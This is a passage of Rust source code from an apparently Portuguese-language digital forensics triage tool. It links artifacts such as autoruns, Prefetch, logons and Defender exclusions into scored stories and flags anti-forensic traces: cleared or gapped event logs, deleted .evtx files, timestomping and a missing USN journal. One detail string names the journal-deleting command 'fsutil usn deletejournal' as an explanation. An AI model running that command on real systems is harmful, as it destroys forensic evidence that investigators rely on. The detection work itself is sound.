        // same tail of the path.
        let key = c.key();
        let tail: Vec<&str> = key.rsplit('\\').take(2).collect();
        if let Some(found) = self.deleted_by_name.get(c.name().to_lowercase().as_str()) {
            let best = found.iter().map(|&i| &self.deleted[i]).max_by_key(|d| {
                let p = d.path.to_lowercase().replace('/', "\\");
                (p.ends_with(&key) as u8 * 4) + (tail.len() == 2 && p.ends_with(&format!("{}\\{}", tail[1], tail[0]))) as u8 * 2 + d.readable as u8
            });
            if let Some(d) = best {
                let p = d.path.to_lowercase().replace('/', "\\");
                let orphan = p.starts_with("$orphanfiles\\");
                if p.ends_with(&key) || orphan || (tail.len() == 2 && p.ends_with(&format!("{}\\{}", tail[1], tail[0]))) {
                    let e = Entry { id: d.id, parent: d.parent, name: c.name().to_string(), size: d.size, deleted: true, recovery: d.recovery, created: d.created.clone(), modified: d.modified.clone(), changed: d.changed.clone(), flags: d.flags.clone(), readable: d.readable, ..Default::default() };
                    let mut s = DiskState::found(c, "deleted", d.volume, &e, d.path.clone());
                    if !p.ends_with(&key) {
                        s.note = Some(format!("Encontrado apagado como {} (pasta original desconhecida ou renomeada)", d.path));
                    }
                    return s;
                }
            }
        }
        match c.drive {
            Some(d) if d != 'c' && !c.unix => DiskState::missing(c, "elsewhere", Some(format!("A unidade {}: não foi identificada nesta imagem.", d.to_ascii_uppercase()))),
            _ => DiskState::missing(c, "missing", None),
        }
    }
}

// ------------------------------------------------------------------ vocabulary

fn role_of(action: &str, category: &str) -> &'static str {
    match action {
        "autorun" | "service" | "scheduled-task" | "winlogon" | "ifeo" | "cron" | "systemd" | "ssh-authorized-key" => "persistence",
        "bam" | "userassist" | "amcache" | "shimcache" | "shell-history" | "runmru" | "prefetch" => "execution",
        "download" => "arrival",
        "shortcut" | "typed-path" => "access",
        "recycle-bin" | "deleted-key" => "removal",
        "rdp-outbound" | "ssh-session" | "hosts-entry" | "visit" | "interface" => "network",
        "defender-exclusion" | "defender-disabled" => "defense",
        "account" | "admin-member" | "last-logon" | "logon" | "logon-failed" | "logoff" => "account",
        "profile" if category == "user" => "account",
        "profile" => "network",
        "rdp-enabled" | "proxy" | "autologon" => "config",
        "usb" => "device",
        "installed" => "software",
        _ => "other",
    }
}

pub fn role_label(role: &str) -> &'static str {
    match role {
        "persistence" => "Persistência",
        "execution" => "Execução",
        "arrival" => "Chegada",
        "access" => "Acesso",
        "removal" => "Remoção",
        "network" => "Rede",
        "defense" => "Defesas",
        "account" => "Conta",
        "disk" => "Disco",
        "config" => "Configuração",
        "device" => "Dispositivo",
        "software" => "Instalação",
        _ => "Outros",
    }
}

fn action_label(action: &str) -> &'static str {
    match action {
        "autorun" => "Inicialização automática",
        "service" => "Serviço",
        "scheduled-task" => "Tarefa agendada",
        "winlogon" => "Winlogon",
        "ifeo" => "Depurador forçado (IFEO)",
        "cron" => "Cron",
        "systemd" => "systemd",
        "ssh-authorized-key" => "Chave SSH autorizada",
        "bam" => "BAM",
        "userassist" => "UserAssist",
        "amcache" => "Amcache",
        "shimcache" => "ShimCache",
        "shell-history" => "Histórico do shell",
        "runmru" => "Executar (Win+R)",
        "prefetch" => "Prefetch",
        "download" => "Download",
        "shortcut" => "Atalho",
        "typed-path" => "Caminho digitado",
        "recycle-bin" => "Lixeira",
        "deleted-key" => "Chave apagada",
        "rdp-outbound" => "RDP de saída",
        "ssh-session" => "Sessão SSH",
        "hosts-entry" => "Arquivo hosts",
        "visit" => "Navegador",
        "interface" => "Interface de rede",
        "defender-exclusion" => "Exclusão do Defender",
        "defender-disabled" => "Defender desativado",
        "account" => "Conta",
        "profile" => "Perfil",
        "admin-member" => "Administradores",
        "last-logon" => "Último logon",
        "logon" => "Logon",
        "logon-failed" => "Falha de logon",
        "logoff" => "Fim de sessão",
        "disk" => "Disco",
        "rdp-enabled" => "RDP habilitado",
        "proxy" => "Proxy",
        "autologon" => "Logon automático",
        "usb" => "USB",
        "installed" => "Programa instalado",
        _ => "Artefato",
    }
}

fn severity_rank(s: &str) -> u8 {
    match s {
        "alta" => 0,
        "média" => 1,
        _ => 2,
    }
}

pub fn iso_ms(s: &str) -> Option<i64> {
    if !s.ends_with('Z') {
        return None;
    }
    chrono::DateTime::parse_from_rfc3339(s).ok().map(|t| t.timestamp_millis())
}

fn short_time(s: &str) -> String {
    let t = s.trim_end_matches('Z');
    let t = t.split('.').next().unwrap_or(t).replace('T', " ");
    if s.ends_with('Z') {
        format!("{t} UTC")
    } else {
        t
    }
}

fn field<'a>(f: &'a Finding, k: &str) -> Option<&'a str> {
    f.fields.get(k).and_then(|v| v.as_str()).filter(|s| !s.is_empty())
}

fn user_from_source(source: &str) -> Option<String> {
    let parts: Vec<&str> = source.split(['\\', '/']).collect();
    let i = parts.iter().position(|p| p.eq_ignore_ascii_case("Users") || p.eq_ignore_ascii_case("home"))?;
    parts.get(i + 1).map(|s| s.to_string())
}

// ------------------------------------------------------------------ building

/// What one finding is about.
#[derive(Default)]
struct Cites {
    /// (path, is it the subject: not a system tool that merely runs it)
    files: Vec<(Cited, bool)>,
    account: Option<String>,
    hosts: Vec<String>,
}

fn cites_of(f: &Finding, source: &str) -> Cites {
    let unix = source.contains('/');
    let user = field(f, "user.name").map(str::to_string).or_else(|| user_from_source(source));
    let user = user.as_deref();
    let mut raw: Vec<String> = Vec::new();
    for k in ["file.path", "process.executable", "file.target_path"] {
        if let Some(v) = field(f, k) {
            raw.push(v.to_string());
        }
    }
    for k in ["process.command_line", "process.args", "registry.values"] {
        if let Some(v) = field(f, k) {
            raw.extend(paths_in(v, unix));
        }
    }
    if f.action == "typed-path" || f.action == "defender-exclusion" {
        raw.clear();
    }
    let mut files: Vec<(Cited, bool)> = Vec::new();
    for r in raw {
        if let Some(c) = normalize(&r, user) {
            if !files.iter().any(|(x, _)| x.key() == c.key()) {
                files.push((c, false));
            }
        }
    }
    for (c, subject) in files.iter_mut() {
        *subject = !c.system();
    }
    let account = match f.action {
        "account" | "admin-member" | "last-logon" | "logon" | "logon-failed" | "ssh-authorized-key" => field(f, "user.name").map(str::to_string).or_else(|| (f.action == "admin-member").then(|| field(f, "user.id").map(str::to_string)).flatten()),
        "profile" if f.category == "user" => field(f, "user.name").map(str::to_string),
        _ => None,
    };
    let mut hosts: Vec<String> = Vec::new();
    for k in ["destination.address", "dns.question.name"] {
        if let Some(v) = field(f, k) {
            hosts.push(v.to_ascii_lowercase());
        }
    }
    if matches!(f.action, "logon" | "logon-failed") {
        if let Some(v) = field(f, "source.ip").or(field(f, "source.address")) {
            hosts.push(v.to_ascii_lowercase());
        }
    }
    for k in ["process.command_line", "process.args", "url.full", "registry.values"] {
        if let Some(v) = field(f, k) {
            hosts.extend(hosts_in(v));
        }
    }
    let mut seen = HashSet::new();
    hosts.retain(|h| !h.is_empty() && h != "localhost" && seen.insert(h.clone()));
    Cites { files, account: account.map(|a| a.trim().to_string()).filter(|a| !a.is_empty()), hosts }
}

#[derive(Default)]
struct Acc {
    kind: &'static str,
    title: String,
    subject: String,
    cited: Option<Cited>,
    aliases: BTreeSet<String>,
    roles: BTreeSet<&'static str>,
    actions: BTreeSet<&'static str>,
    reasons: Vec<String>,
    suspicious: bool,
    evidence: Vec<Evidence>,
    runs: u64,
    hosts: BTreeSet<String>,
    // accounts
    admin: bool,
    ssh: bool,
    failed: u64,
    logons: Option<u64>,
    created: Option<String>,
    last_logon: Option<String>,
    disabled: bool,
    rid: Option<u64>,
}

impl Acc {
    fn reason(&mut self, r: impl Into<String>) {
        let r = r.into();
        if !self.reasons.contains(&r) {
            self.reasons.push(r);
        }
    }
    fn add(&mut self, f: &Finding, ev: &Evidence) {
        let role = ev.role;
        if role != "other" {
            self.roles.insert(role);
        }
        self.actions.insert(f.action);
        if let Some(s) = &f.suspicious {
            self.suspicious = true;
            for part in s.split(", ") {
                self.reason(part.to_string());
            }
        }
        for (k, label) in [("service.name", "serviço"), ("task.name", "tarefa"), ("registry.value", "valor do registro"), ("process.name", "IFEO")] {
            if let Some(v) = field(f, k) {
                if !(k == "process.name" && f.action != "ifeo") {
                    self.aliases.insert(format!("{label} {v}"));
                }
            }
        }
        if f.action == "userassist" {
            self.runs += f.fields.get("process.run_count").and_then(|v| v.as_u64()).unwrap_or(0);
        }
        if f.action == "download" {
            if let Some(u) = field(f, "url.full") {
                self.hosts.extend(hosts_in(u));
            }
        }
        match f.action {
            "account" => {
                self.created = self.created.take().or(f.time.clone());
                self.logons = f.fields.get("user.logon_count").and_then(|v| v.as_u64()).or(self.logons);
                self.failed += f.fields.get("user.failed_count").and_then(|v| v.as_u64()).unwrap_or(0);
                self.disabled |= f.fields.get("user.disabled").and_then(|v| v.as_bool()).unwrap_or(false);
                self.rid = f.fields.get("user.id").and_then(|v| v.as_u64().or_else(|| v.as_str().and_then(|s| s.parse().ok()))).or(self.rid);
                if let Some(t) = field(f, "user.last_logon") {
                    self.last_logon = Some(t.to_string());
                }
            }
            "admin-member" => self.admin = true,
            "ssh-authorized-key" => self.ssh = true,
            "logon-failed" => self.failed += 1,
            "logon" => self.logons = Some(self.logons.unwrap_or(0) + 1),
            "last-logon" => self.last_logon = self.last_logon.take().or(f.time.clone()),
            _ => {}
        }
        if self.evidence.len() < MAX_EVIDENCE * 4 {
            self.evidence.push(ev.clone());
        }
    }
}

fn disk_phrase(d: &DiskState) -> String {
    match d.state {
        "present" => "presente no disco".into(),
        "deleted" if d.recoverable() => "apagado, ainda recuperável".into(),
        "deleted" => "apagado, conteúdo sobrescrito".into(),
        "recycled" => "na Lixeira, recuperável".into(),
        "elsewhere" => "em outra unidade".into(),
        _ => "não está mais no disco".into(),
    }
}

fn summary(a: &Acc, disk: Option<&DiskState>) -> String {
    let mut parts: Vec<String> = Vec::new();
    let labels = |role: &str| -> Vec<&'static str> {
        let mut v: Vec<&'static str> = a.evidence.iter().filter(|e| e.role == role).map(|e| e.label).collect();
        v.dedup();
        let mut seen = HashSet::new();
        v.retain(|l| seen.insert(*l));
        v
    };
    match a.kind {
        "account" => {
            if let Some(t) = &a.created {
                parts.push(format!("conta criada em {}", short_time(t)));
            }
            if a.admin {
                parts.push("membro de Administradores".into());
            }
            if let Some(n) = a.logons {
                parts.push(format!("{n} logon(s)"));
            }
            if let Some(t) = &a.last_logon {
                parts.push(format!("último em {}", short_time(t)));
            }
            if a.failed > 0 {
                parts.push(format!("{} falha(s) de logon", a.failed));
            }
            if a.ssh {
                parts.push("chave SSH autorizada".into());
            }
            if a.disabled {
                parts.push("desabilitada".into());
            }
        }
        "host" => {
            if a.roles.contains("arrival") {
                parts.push("origem de download".into());
            }
            if a.roles.contains("execution") || a.roles.contains("persistence") {
                let mut l = labels("execution");
                l.extend(labels("persistence"));
                parts.push(format!("citado em comandos ({})", l.join(", ")));
            }
            if a.roles.contains("network") {
                parts.push(format!("rede ({})", labels("network").join(", ")));
            }
            if a.roles.contains("account") {
                parts.push("logons vindos dele".into());
            }
        }
        _ => {
            if a.roles.contains("arrival") {
                parts.push(if a.hosts.is_empty() { "chegou por download".into() } else { format!("baixado de {}", a.hosts.iter().take(2).cloned().collect::<Vec<_>>().join(", ")) });
            }
            if a.roles.contains("execution") {
                let l = labels("execution");
                parts.push(format!("executado ({}{})", l.join(", "), if a.runs > 0 { format!("; {}× pela interface", a.runs) } else { String::new() }));
            }
            if a.roles.contains("persistence") {
                let names: Vec<String> = a.aliases.iter().take(3).cloned().collect();
                parts.push(format!("inicia sozinho ({})", if names.is_empty() { labels("persistence").join(", ") } else { names.join(", ") }));
            }
            if a.roles.contains("access") {
                parts.push("aberto por atalho".into());
            }
            if a.roles.contains("removal") {
                parts.push(labels("removal").iter().map(|l| if *l == "Lixeira" { "enviado para a Lixeira" } else { "chave do registro apagada" }).collect::<Vec<_>>().join(", "));
            }
            if a.roles.contains("network") {
                parts.push(format!("rede ({})", labels("network").join(", ")));
            }
            if a.roles.contains("defense") {
                parts.push("defesas afetadas".into());
            }
            if let Some(d) = disk {
                parts.push(disk_phrase(d));
            }
        }
    }
    parts.join(" · ")
}

/// Everything at once, after the triage has read every volume.
pub fn build(findings: &[(Finding, String, bool)], vols: &[Vol], c: &Collector) -> Result<Insights, String> {
    let report = |done: usize, phase: &'static str| crate::operations::report_progress("triagem", "triage-insight", phase, done, 5, "etapas", 0);
    report(0, "Lendo o que os artefatos citam");
    let cites: Vec<Cites> = findings.iter().map(|(f, s, _)| cites_of(f, s)).collect();
    let os_install = findings.iter().find(|(f, _, _)| f.category == "host" && f.action == "os").and_then(|(f, _, _)| f.time.as_deref()).and_then(iso_ms);

    // ---- state on disk of every cited path
    report(1, "Conferindo os caminhos no disco");
    let mut resolver = Resolver::new(vols, c);
    let mut states: HashMap<String, DiskState> = HashMap::new();
    let mut cited_by: HashMap<String, (BTreeSet<&'static str>, bool)> = HashMap::new();
    let mut order: Vec<Cited> = Vec::new();
    for ((f, _, _), x) in findings.iter().zip(&cites) {
        for (p, _) in &x.files {
            let k = p.key();
            let e = cited_by.entry(k.clone()).or_insert_with(|| {
                order.push(p.clone());
                (BTreeSet::new(), false)
            });
            e.0.insert(action_label(f.action));
            e.1 |= f.suspicious.is_some();
        }
    }
    let truncated = order.len() > MAX_CITED;
    for (i, p) in order.iter().take(MAX_CITED).enumerate() {
        if i % 256 == 0 {
            crate::operations::check()?;
        }
        states.insert(p.key(), resolver.resolve(p));
    }
    // Files sent to the Recycle Bin live on as `$R…` beside the `$I…` that names them.
    for ((f, source, _), x) in findings.iter().zip(&cites) {
        if f.action != "recycle-bin" {
            continue;
        }
        let (Some((orig, _)), Some(rname)) = (x.files.first(), field(f, "file.recycle_name")) else { continue };
        if states.get(&orig.key()).map(|s| s.state == "present").unwrap_or(false) {
            continue;
        }
        let Some(v) = vols.iter().position(|v| source.starts_with(&format!("{}\\", v.label))) else { continue };
        let rel_i = &source[vols[v].label.len() + 1..];
        let Some((dir, _)) = rel_i.rsplit_once(['\\', '/']) else { continue };
        let r = Cited { drive: None, rel: format!("{dir}\\{rname}"), unix: false };
        if let Some(mut s) = resolver.on(v, &r) {
            s.state = "recycled";
            s.cited = orig.display();
            s.note = Some(format!("Conteúdo guardado pela Lixeira em {}", s.path.clone().unwrap_or_default()));
            states.insert(orig.key(), s);
        }
    }

    // ---- stories
    report(2, "Montando as histórias");
    let mut accs: BTreeMap<String, Acc> = BTreeMap::new();
    let mut visits: Vec<(usize, Vec<String>)> = Vec::new();
    let mut exclusions: Vec<(Cited, usize)> = Vec::new();
    for (i, ((f, source, deleted), x)) in findings.iter().zip(&cites).enumerate() {
        if f.action == "defender-exclusion" {
            if field(f, "defender.exclusion_type").map(|t| t.eq_ignore_ascii_case("Paths")).unwrap_or(false) {
                if let Some(c) = field(f, "defender.exclusion").and_then(|p| normalize(p, None)) {
                    exclusions.push((c, i));
                }
            }
            continue;
        }
        if f.action == "visit" {
            visits.push((i, x.hosts.clone()));
            continue;
        }
        let ev = Evidence { time: f.time.clone(), role: role_of(f.action, f.category), label: action_label(f.action), message: f.message.clone(), source: source.clone(), suspicious: f.suspicious.clone(), deleted: *deleted };
        let mut keys: Vec<String> = Vec::new();
        for (p, subject) in &x.files {
            if !*subject {
                continue;
            }
            let k = format!("file:{}", p.key());
            accs.entry(k.clone()).or_insert_with(|| Acc { kind: "file", title: p.name().to_string(), subject: p.display(), cited: Some(p.clone()), ..Default::default() });
            keys.push(k);
        }
        if let Some(a) = &x.account {
            let k = format!("account:{}", a.to_lowercase());
            accs.entry(k.clone()).or_insert_with(|| Acc { kind: "account", title: a.clone(), subject: a.clone(), ..Default::default() });
            keys.push(k);
        }
        // Networks and interfaces describe the machine itself, not a destination.
        if !matches!(f.action, "interface" | "profile") {
            for h in &x.hosts {
                let k = format!("host:{h}");
                accs.entry(k.clone()).or_insert_with(|| Acc { kind: "host", title: h.clone(), subject: h.clone(), ..Default::default() });
                keys.push(k);
            }
        }
        if keys.is_empty() && f.suspicious.is_some() {
            let lnk = field(f, "file.lnk_path").map(|p| p.rsplit(['\\', '/']).next().unwrap_or(p));
            if let Some(name) = field(f, "service.name").or(field(f, "task.name")).or(field(f, "process.name")).or(field(f, "registry.value")).or(field(f, "registry.key")).or(lnk) {
                let k = format!("item:{}:{}", f.action, name.to_lowercase());
                accs.entry(k.clone()).or_insert_with(|| Acc { kind: "item", title: format!("{} {name}", action_label(f.action)), subject: name.to_string(), ..Default::default() });
                keys.push(k);
            }
        }
        for k in keys {
            if let Some(a) = accs.get_mut(&k) {
                a.add(f, &ev);
            }
        }
    }
    // Browsing only joins hosts something else already points at.
    for (i, hosts) in visits {
        let (f, source, deleted) = &findings[i];
        for h in hosts {
            if let Some(a) = accs.get_mut(&format!("host:{h}")) {
                let ev = Evidence { time: f.time.clone(), role: "network", label: action_label(f.action), message: f.message.clone(), source: source.clone(), suspicious: f.suspicious.clone(), deleted: *deleted };
                a.add(f, &ev);
            }
        }
    }
    // Prefetch names an executable without its folder: join only when unambiguous.
    let mut by_name: HashMap<String, Vec<String>> = HashMap::new();
    for (k, a) in &accs {
        if a.kind == "file" {
            by_name.entry(a.title.to_lowercase()).or_default().push(k.clone());
        }
    }
    for (exe, pf) in &c.prefetch {
        if let Some(keys) = by_name.get(exe).filter(|k| k.len() == 1) {
            let a = accs.get_mut(&keys[0]).unwrap();
            a.roles.insert("execution");
            a.actions.insert("prefetch");
            a.evidence.push(Evidence { time: pf.modified.clone(), role: "execution", label: "Prefetch", message: format!("Prefetch registra a execução de {} (última em {})", a.title, pf.modified.as_deref().map(short_time).unwrap_or_else(|| "?".into())), source: pf.path.clone(), suspicious: None, deleted: false });
        }
    }
    // Defender path exclusions that cover a story's file.
    for (exc, i) in &exclusions {
        let ek = exc.key();
        let (f, source, deleted) = &findings[*i];
        for a in accs.values_mut().filter(|a| a.kind == "file") {
            let k = a.cited.as_ref().map(|c| c.key()).unwrap_or_default();
            if k == ek || k.starts_with(&format!("{ek}\\")) {
                a.roles.insert("defense");
                a.actions.insert("defender-exclusion");
                a.reason(format!("dentro de uma exclusão do Defender ({})", exc.display()));
                a.evidence.push(Evidence { time: f.time.clone(), role: "defense", label: action_label(f.action), message: f.message.clone(), source: source.clone(), suspicious: f.suspicious.clone(), deleted: *deleted });
            }
        }
    }
    let mut stories: Vec<Story> = Vec::new();
    for (key, mut a) in accs {
        let disk = a.cited.as_ref().and_then(|c| states.get(&c.key())).cloned();
        let cited = a.cited.clone();
        // Hard anomalies make a story worth attention on their own; soft ones only add
        // to its weight (per-user installs live in AppData, installers get deleted).
        let mut anomaly = 0u32;
        let mut soft = 0u32;
        if let (Some(d), Some(c)) = (&disk, &cited) {
            let acted = a.roles.contains("execution") || a.roles.contains("persistence") || a.roles.contains("arrival");
            let corroborated = a.actions.len() >= 2 || a.suspicious || a.roles.contains("persistence");
            match d.state {
                "deleted" if acted => {
                    if corroborated {
                        anomaly += 5;
                    } else {
                        soft += 3;
                    }
                    a.reason(if d.recoverable() { "apagado do disco depois de usado (ainda recuperável)" } else { "apagado do disco depois de usado" });
                }
                "recycled" if acted => {
                    anomaly += 3;
                    a.reason("enviado para a Lixeira depois de usado");
                }
                "missing" if a.roles.contains("persistence") => {
                    anomaly += 4;
                    a.reason("configurado para iniciar, mas o arquivo não está mais no disco");
                }
                _ => {}
            }
            if d.stomped() {
                anomaly += 4;
                a.reason("datas do arquivo possivelmente alteradas");
            }
            if c.executable() && acted && c.staging() {
                anomaly += 2;
                a.reason("executável em pasta de arquivos temporários, downloads ou compartilhada");
            } else if c.executable() && acted && c.user_writable() {
                soft += 2;
                a.reason("executável em pasta gravável pelo usuário");
            }
            if a.roles.contains("defense") {
                anomaly += 4;
            }
            if let Some(path) = &d.path {
                a.evidence.push(Evidence { time: d.created.clone(), role: "disk", label: "Disco", message: format!("{}: {path}{}", disk_phrase(d), d.note.as_deref().map(|n| format!(" · {n}")).unwrap_or_default()), source: d.volume.map(|v| format!("Volume {}", v + 1)).unwrap_or_default(), suspicious: None, deleted: d.state != "present" });
            }
        }
        let interesting = match a.kind {
            "account" => a.suspicious || a.ssh || (a.admin && a.rid.map(|r| r >= 1000).unwrap_or(true)) || a.failed > 0,
            "host" => a.suspicious || a.actions.len() >= 2 || a.roles.contains("arrival"),
            _ => a.suspicious || anomaly > 0 || a.roles.contains("persistence") || a.roles.contains("defense"),
        };
        if !interesting {
            continue;
        }
        if a.kind == "account" && a.admin && a.rid.map(|r| r >= 1000).unwrap_or(false) {
            a.reason("conta criada localmente com poder de administrador");
        }
        let sources = a.actions.len();
        let score = a.roles.len() as u32 * 2 + sources as u32 + if a.suspicious { 4 } else { 0 } + a.reasons.len().min(4) as u32 + anomaly + soft;
        let attention = if score >= 14 || (a.suspicious && anomaly > 0) { "alta" } else if a.suspicious || anomaly > 0 || score >= 8 { "média" } else { "baixa" };
        a.evidence.sort_by(|x, y| x.time.as_deref().unwrap_or("~").cmp(y.time.as_deref().unwrap_or("~")));
        let times: Vec<&str> = a.evidence.iter().filter_map(|e| e.time.as_deref()).collect();
        let (first, last) = (times.first().map(|s| s.to_string()), times.last().map(|s| s.to_string()));
        let text = summary(&a, disk.as_ref());
        if a.evidence.len() > MAX_EVIDENCE {
            // Keep what makes the story: flagged evidence first, then the earliest.
            let (mut keep, rest): (Vec<Evidence>, Vec<Evidence>) = a.evidence.drain(..).partition(|e| e.suspicious.is_some() || e.role == "disk");
            keep.truncate(MAX_EVIDENCE / 2);
            keep.extend(rest.into_iter().take(MAX_EVIDENCE - keep.len()));
            keep.sort_by(|x, y| x.time.as_deref().unwrap_or("~").cmp(y.time.as_deref().unwrap_or("~")));
            a.evidence = keep;
        }
        stories.push(Story { key, kind: a.kind, title: a.title, subject: a.subject, aliases: a.aliases.into_iter().collect(), roles: a.roles.into_iter().collect(), sources, attention, score, reasons: a.reasons, summary: text, first, last, evidence: a.evidence, disk });
    }
    stories.sort_by(|x, y| y.score.cmp(&x.score).then_with(|| x.title.cmp(&y.title)));
    let stories_total = stories.len();
    stories.truncate(MAX_STORIES);

    // ---- cited paths that are not on the disk
    let story_of: HashMap<String, String> = stories.iter().filter(|s| s.kind == "file").map(|s| (s.key.trim_start_matches("file:").to_string(), s.key.clone())).collect();
    let mut counts: BTreeMap<&'static str, usize> = BTreeMap::new();
    let mut rows: Vec<PathRow> = Vec::new();
    for (k, s) in &states {
        *counts.entry(s.state).or_default() += 1;
        if s.state == "present" {
            continue;
        }
        let (by, suspicious) = cited_by.get(k).cloned().unwrap_or_default();
        rows.push(PathRow { disk: s.clone(), by: by.into_iter().collect(), suspicious, story: story_of.get(k).cloned() });
    }
    let rank = |r: &PathRow| -> u8 {
        match r.disk.state {
            "deleted" if r.disk.recoverable() => 0,
            "recycled" => 1,
            "missing" if r.by.iter().any(|b| matches!(*b, "Inicialização automática" | "Serviço" | "Tarefa agendada" | "Winlogon" | "Cron" | "systemd")) => 2,
            "deleted" => 3,
            "missing" => 4,
            _ => 5,
        }
    };
    rows.sort_by(|a, b| (rank(a), !a.suspicious, a.story.is_none()).cmp(&(rank(b), !b.suspicious, b.story.is_none())).then_with(|| a.disk.cited.cmp(&b.disk.cited)));
    let rows_total = rows.len();
    rows.truncate(500);
    let paths = PathSummary { total: states.len(), counts: counts.into_iter().collect(), rows, truncated: truncated || rows_total > 500 };

    // ---- anti-forensic signals
    report(3, "Procurando sinais de limpeza e ocultação");
    let mut signals: Vec<Signal> = Vec::new();
    let mut logs: Vec<LogCheck> = Vec::new();
    for (source, copy) in &c.evtx {
        let name = source.rsplit(['\\', '/']).next().unwrap_or(source).to_ascii_lowercase();
        if !CHECKED_LOGS.contains(&name.as_str()) {
            continue;
        }
        crate::operations::check()?;
        match read_evtx(copy, 3_000_000) {
            Ok((recs, bad)) => logs.push(check_log(source, recs, bad)),
            Err(e) => {
                if e.contains("cancelad") {
                    return Err(e);
                }
                logs.push(LogCheck { file: source.clone(), error: Some(e), ..Default::default() });
            }
        }
    }
    for l in &logs {
        let short = l.file.rsplit(['\\', '/']).next().unwrap_or(&l.file).to_string();
        for cl in l.clears.iter().take(20) {
            signals.push(Signal {
                kind: "log-cleared",
                severity: "alta",
                title: format!("Log de eventos “{}” limpo", cl.channel),
                detail: format!("{short} registra (evento {}) que {} apagou todo o log em {}. O que havia antes disso só pode ser recuperado do espaço livre ou de cópias.", cl.event, if cl.user.is_empty() { "alguém".to_string() } else { format!("a conta {}", cl.user) }, short_time(&cl.time)),
                time: Some(cl.time.clone()),
                end: None,
                items: Vec::new(),
                actions: Vec::new(),
            });
        }
        if !l.gaps.is_empty() {
            let missing: u64 = l.gaps.iter().map(|g| g.missing).sum();
            signals.push(Signal {
                kind: "log-gap",
                severity: if l.unreadable == 0 { "alta" } else { "média" },
                title: format!("Registros faltando na numeração de {short}"),
                detail: format!(
                    "{} intervalo(s), {missing} registro(s) ausentes na sequência. Os logs do Windows numeram cada registro em ordem; um buraco no meio é o rastro típico de edição seletiva.{}",
                    l.gaps.len(),
                    if l.unreadable > 0 { format!(" Atenção: {} registro(s) deste arquivo não puderam ser lidos e podem explicar parte dos buracos.", l.unreadable) } else { String::new() }
                ),
                time: l.gaps[0].from.clone(),
                end: l.gaps.last().and_then(|g| g.to.clone()),
                items: l.gaps.iter().take(12).map(|g| format!("#{} → #{}: {} faltando ({} → {})", g.after, g.before, g.missing, g.from.as_deref().map(short_time).unwrap_or_default(), g.to.as_deref().map(short_time).unwrap_or_default())).collect(),
                actions: Vec::new(),
            });
        }
    }
    let deleted_logs: Vec<&FileRef> = c.deleted.iter().filter(|d| d.path.to_ascii_lowercase().ends_with(".evtx")).collect();
    if !deleted_logs.is_empty() {
        let readable = deleted_logs.iter().filter(|d| d.readable && !matches!(d.recovery, Some(recovery::OVERWRITTEN) | Some(recovery::NAME_ONLY))).count();
        let mut times: Vec<&str> = deleted_logs.iter().filter_map(|d| d.changed.as_deref()).collect();
        times.sort();
        signals.push(Signal {
            kind: "evtx-deleted",
            severity: if readable > 0 { "alta" } else { "média" },
            title: format!("{} log(s) de eventos apagado(s)", deleted_logs.len()),
            detail: format!("Arquivos .evtx apagados ainda aparecem nos metadados{}.", if readable > 0 { format!("; {readable} ainda pode(m) ser recuperado(s) sem perda") } else { String::new() }),
            time: times.first().map(|s| s.to_string()),
            end: times.last().map(|s| s.to_string()),
            items: deleted_logs.iter().take(20).map(|d| format!("{} · {}", d.path, d.recovery.unwrap_or("?"))).collect(),
            actions: deleted_logs.iter().filter(|d| d.readable).take(10).map(|d| Action { kind: "recover", label: format!("Recuperar {}", d.path.rsplit(['\\', '/']).next().unwrap_or(&d.path)), volume: Some(d.volume), id: Some(d.id.to_string()), parent: Some(d.parent.to_string()) }).collect(),
        });
    }
    for (index, f) in &c.vols {
        if !f.windows {
            continue;
        }
        let carve = Action { kind: "carve-logs", label: "Procurar logs no espaço livre".into(), volume: Some(*index), id: None, parent: None };
        if f.evtx_live == 0 {
            signals.push(Signal { kind: "evtx-missing", severity: "alta", title: format!("Nenhum log de eventos em uso em {}", f.label), detail: "O Windows mantém dezenas de arquivos .evtx em System32\\winevt\\Logs; nenhum está lá. Blocos de eventos costumam sobreviver no espaço livre.".into(), time: None, end: None, items: Vec::new(), actions: vec![carve] });
        } else if !f.security {
            signals.push(Signal { kind: "evtx-missing", severity: "média", title: format!("Security.evtx não está em uso em {}", f.label), detail: "O log de segurança (logons, contas, processos) não está na pasta dos logs. Pode ter sido apagado; procure seus blocos no espaço livre.".into(), time: None, end: None, items: Vec::new(), actions: vec![carve] });
        }
        if f.kind == "NTFS" && !f.usn {
            signals.push(Signal { kind: "usn-missing", severity: "baixa", title: format!("Diário USN ausente em {}", f.label), detail: "O Windows mantém o $UsnJrnl ativo por padrão no volume do sistema. A ausência pode indicar que foi apagado (fsutil usn deletejournal) ou que a imagem não é de um Windows em uso.".into(), time: None, end: None, items: Vec::new(), actions: Vec::new() });
        }
        if f.prefetch == 0 {
            signals.push(Signal { kind: "prefetch-empty", severity: "baixa", title: format!("Prefetch vazio em {}", f.label), detail: "Sem arquivos .pf: o Prefetch pode estar desativado (comum em servidores) ou ter sido limpo.".into(), time: None, end: None, items: Vec::new(), actions: Vec::new() });
        }
    }
    if !c.stomped.is_empty() {
        let mut list: Vec<&FileRef> = c.stomped.iter().collect();
        let weight = |d: &FileRef| {
            let c = normalize(&format!("C:\\{}", d.path), None);
            let exec = c.as_ref().map(|c| c.executable()).unwrap_or(false);
            let writable = c.as_ref().map(|c| c.user_writable()).unwrap_or(false);
            (!(exec && writable), !exec, d.deleted)
        };
        list.sort_by_key(|d| weight(d));
        let priority = list.iter().filter(|d| !weight(d).1).count();
        signals.push(Signal {
            kind: "timestomp",
            severity: if priority > 0 { "média" } else { "baixa" },
            title: format!("Datas possivelmente alteradas em {} arquivo(s){}", c.stomped.len(), if priority > 0 { format!(", {priority} executável(is) ou script(s)") } else { String::new() }),
            detail: "A data de criação gravada no $STANDARD_INFORMATION é anterior à do $FILE_NAME, ou tem segundos redondos que o $FILE_NAME não tem. Ferramentas de alteração de datas deixam esse rastro; instaladores e descompactadores também. Priorize executáveis e scripts e o que aparece nas histórias.".into(),
            time: None,
            end: None,
            items: list.iter().take(20).map(|d| format!("{}{}", d.path, if d.deleted { " (apagado)" } else { "" })).collect(),
            actions: list.iter().filter(|d| !d.deleted).take(8).map(|d| Action { kind: "open", label: format!("Abrir {}", d.path.rsplit(['\\', '/']).next().unwrap_or(&d.path)), volume: Some(d.volume), id: Some(d.id.to_string()), parent: Some(d.parent.to_string()) }).collect(),
        });
    }
    // Mass deletions: metadata changed (usually the deletion itself) in a burst.
    let mut buckets: BTreeMap<i64, Vec<&FileRef>> = BTreeMap::new();
    for d in &c.deleted {
        if let Some(ms) = d.changed.as_deref().and_then(iso_ms) {
            buckets.entry(ms.div_euclid(600_000)).or_default().push(d);
        }
